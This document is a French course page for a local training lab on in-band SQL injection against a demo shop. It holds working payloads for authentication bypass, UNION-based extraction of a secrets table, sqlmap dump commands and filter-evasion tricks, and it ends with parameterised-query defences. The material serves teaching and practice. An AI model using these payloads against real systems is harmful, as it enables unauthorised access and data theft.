# L'Échoppe Bavarde — Injection SQL (In-Band)

Challenge cible : **http://localhost:5001/** (boutique). Formulaire de connexion sur `/`, recherche produit sur `/products?search=`.

> Ce poste couvre l'injection **in-band** (error-based et UNION-based) — le résultat de
> l'injection est directement visible dans la réponse. Les autres familles de SQLi ont chacune
> leur propre poste dédié, avec un flag distinct à obtenir avec LA technique correspondante :
> **blind boolean** → poste "Le Configurateur" (`courses/01b-sqli-blind-boolean.md`),
> **blind time-based** → poste "Vérificateur de coupon" (`courses/01c-sqli-blind-time.md`),
> **NoSQL (MongoDB)** → poste "API nouvelle génération" (`courses/01d-sqli-nosql-injection.md`).

## Résumé

Une injection SQL survient quand une application insère ton texte directement dans une requête SQL au lieu de le traiter comme une simple donnée. Le moteur SQL exécute alors une partie de ce que TU as écrit comme si c'était du code légitime : tu peux changer la condition d'une requête, en greffer une seconde, ou faire fuiter des données d'une autre table — jusqu'à contourner une authentification ou lire une base entière sans aucun mot de passe.

## Sous-types

### In-band (la plus simple)
Le résultat de l'injection apparaît directement dans la réponse HTTP. Deux variantes : **error-based** (le message d'erreur SQL renvoyé par le serveur révèle des données) et **UNION-based** (on greffe un `UNION SELECT` qui ajoute les données voulues au résultat normal).

### Blind (aveugle) — postes dédiés
Aucune donnée ni erreur n'apparaît dans la réponse, seulement un signal binaire. **Boolean-based** :
la page change (ou pas) selon qu'une condition est vraie ou fausse — pratique-le sur le poste
"Le Configurateur". **Time-based** : on force un délai (`SLEEP()`) et on mesure le temps de
réponse, utile quand même le comportement de la page ne change pas — pratique-le sur le poste
"Vérificateur de coupon". Les commandes détaillées sont dans leurs cours respectifs, pas ici.

### Out-of-band (OOB)
La donnée volée ne repart ni dans la réponse ni par un délai, mais par un canal séparé : le SGBD est forcé à faire une requête DNS ou HTTP vers un serveur que l'attaquant contrôle (ex: `UTL_HTTP` sur Oracle, `xp_dirtree` sur MSSQL), et la donnée volée est encodée dans ce nom de domaine. Rare, utilisé quand in-band et blind sont tous les deux impossibles. Pas de poste dédié dans ce lab (nécessite une infra DNS/HTTP externe à contrôler).

### Second-order
Le payload est stocké sans danger lors de la première requête (ex: un nom d'utilisateur à l'inscription), puis réutilisé tel quel, sans nouvel échappement, dans une requête SQL différente plus tard (ex: un export admin). L'injection "dort" entre les deux.

### NoSQL injection — poste dédié
Même logique sur des bases non-SQL (MongoDB...) : au lieu de casser une syntaxe SQL, on injecte des opérateurs (`{"$ne": null}`, `{"$gt": ""}`) via des champs JSON pour contourner un contrôle d'authentification ou un filtre. Pratique-le sur le poste "API nouvelle génération".

## Comment ça marche

L'application construit sa requête SQL en collant directement ton texte dans la requête :

```sql
SELECT * FROM users WHERE username = '<toi>' AND password = '<toi>'
```

Si tu casses la syntaxe avec un `'`, tu peux réécrire la logique de la requête : ajouter des conditions toujours vraies (`OR 1=1`), fermer la requête avec `--` ou `#`, ou greffer une 2e requête avec `UNION SELECT`.

## 1. Identifier l'injection

Teste ces payloads dans un champ texte (ex: `search`, `username`) :

```
'
"
' OR '1'='1
' OR '1'='1' --
```

- Une erreur SQL qui apparaît → **error-based** possible.
- Le comportement change (plus de résultats, connexion acceptée) sans erreur → **boolean-based**.
- Rien ne change visiblement → tenter du **time-based**.

## 2. Auth bypass direct (login)

Sur `/`, dans le champ `username` :

```
admin' --
admin' #
' OR '1'='1' --
```

But : la requête devient `... WHERE username = 'admin' --' AND password='...'`, le `--` commente la suite → connecté sans connaître le mot de passe.

```bash
curl -s -X POST http://localhost:5001/ -d "username=admin' --" -d "password=x"
```

## 3. UNION-based (récupérer des données d'une autre table)

D'abord, trouver le nombre de colonnes avec `ORDER BY` :

```
1' ORDER BY 1-- -
1' ORDER BY 5-- -   (augmente jusqu'à l'erreur -> nb colonnes = dernier qui marche)
```

Puis injecter un `UNION SELECT` avec le même nombre de colonnes, sur `search` :

```
' UNION SELECT 1,2,3,4-- -
' UNION SELECT name,sqlite_version(),3,4 FROM sqlite_master WHERE type='table'-- -
' UNION SELECT label,value,3,4 FROM secrets-- -
```

En une ligne :

```bash
curl -s "http://localhost:5001/products?search=' UNION SELECT label,value,3,4 FROM secrets-- -"
```

## 4. Pas de résultat visible ? Passe en blind

Si `UNION SELECT` ne fonctionne pas (nombre de colonnes incompatible, résultat non affiché) et
qu'aucune erreur SQL n'apparaît, l'injection existe peut-être quand même — simplement pas en
in-band. Va pratiquer l'extraction sur les postes dédiés : "Le Configurateur" (boolean-based,
`courses/01b-sqli-blind-boolean.md`) et "Vérificateur de coupon" (time-based,
`courses/01c-sqli-blind-time.md`), qui isolent chacune de ces deux techniques sans possibilité
de triche par in-band.

## 5. Automatiser avec sqlmap

```bash
sqlmap -u "http://localhost:5001/products?search=test" --batch --dbs
sqlmap -u "http://localhost:5001/products?search=test" --batch -D main --tables
sqlmap -u "http://localhost:5001/products?search=test" --batch -D main -T secrets --dump
```

Sur le formulaire de login (POST) :

```bash
sqlmap -u "http://localhost:5001/" --data="username=admin&password=x" --batch
```

## 6. Commentaires et contournement de filtres

| Moteur | Commentaire |
|---|---|
| MySQL | `-- ` (avec espace), `#`, `/* */` |
| PostgreSQL | `--`, `/* */` |
| SQLite | `--`, `/* */` |
| MSSQL | `--`, `/* */` |

Contourner un filtre naïf qui bloque les espaces ou mots-clés :

```sql
/**/UNION/**/SELECT/**/           -- remplace les espaces
UniOn SeLeCt                       -- casse mélangée
UNI/**/ON SEL/**/ECT               -- coupe le mot-clé
%0a, %09, %0b                      -- autres séparateurs (newline, tab)
' OR 'a'='a                        -- évite le mot "OR" en majuscule si filtré bêtement
```

## Défense

- Toujours des **requêtes paramétrées** (placeholders `?` ou `%s` liés), jamais de concaténation de chaînes — la correction du challenge serait :

```python
# vulnérable : "SELECT * FROM users WHERE username = '%s'" % username
cur.execute("SELECT * FROM users WHERE username = ?", (username,))
```

- Un ORM avec requêtes préparées par défaut (SQLAlchemy, Django ORM...) élimine la classe de bug entière si on évite `.raw()` / `text()` avec concaténation.
- Principe du moindre privilège sur le compte SQL applicatif (pas de droits `DROP`, pas d'accès aux autres bases).
- Validation de type côté serveur en complément (un id doit être un entier), jamais comme unique protection.
- Un WAF peut aider en profondeur mais se contourne (voir contournement de filtres ci-dessus) — ce n'est jamais la correction, seulement une couche de plus.
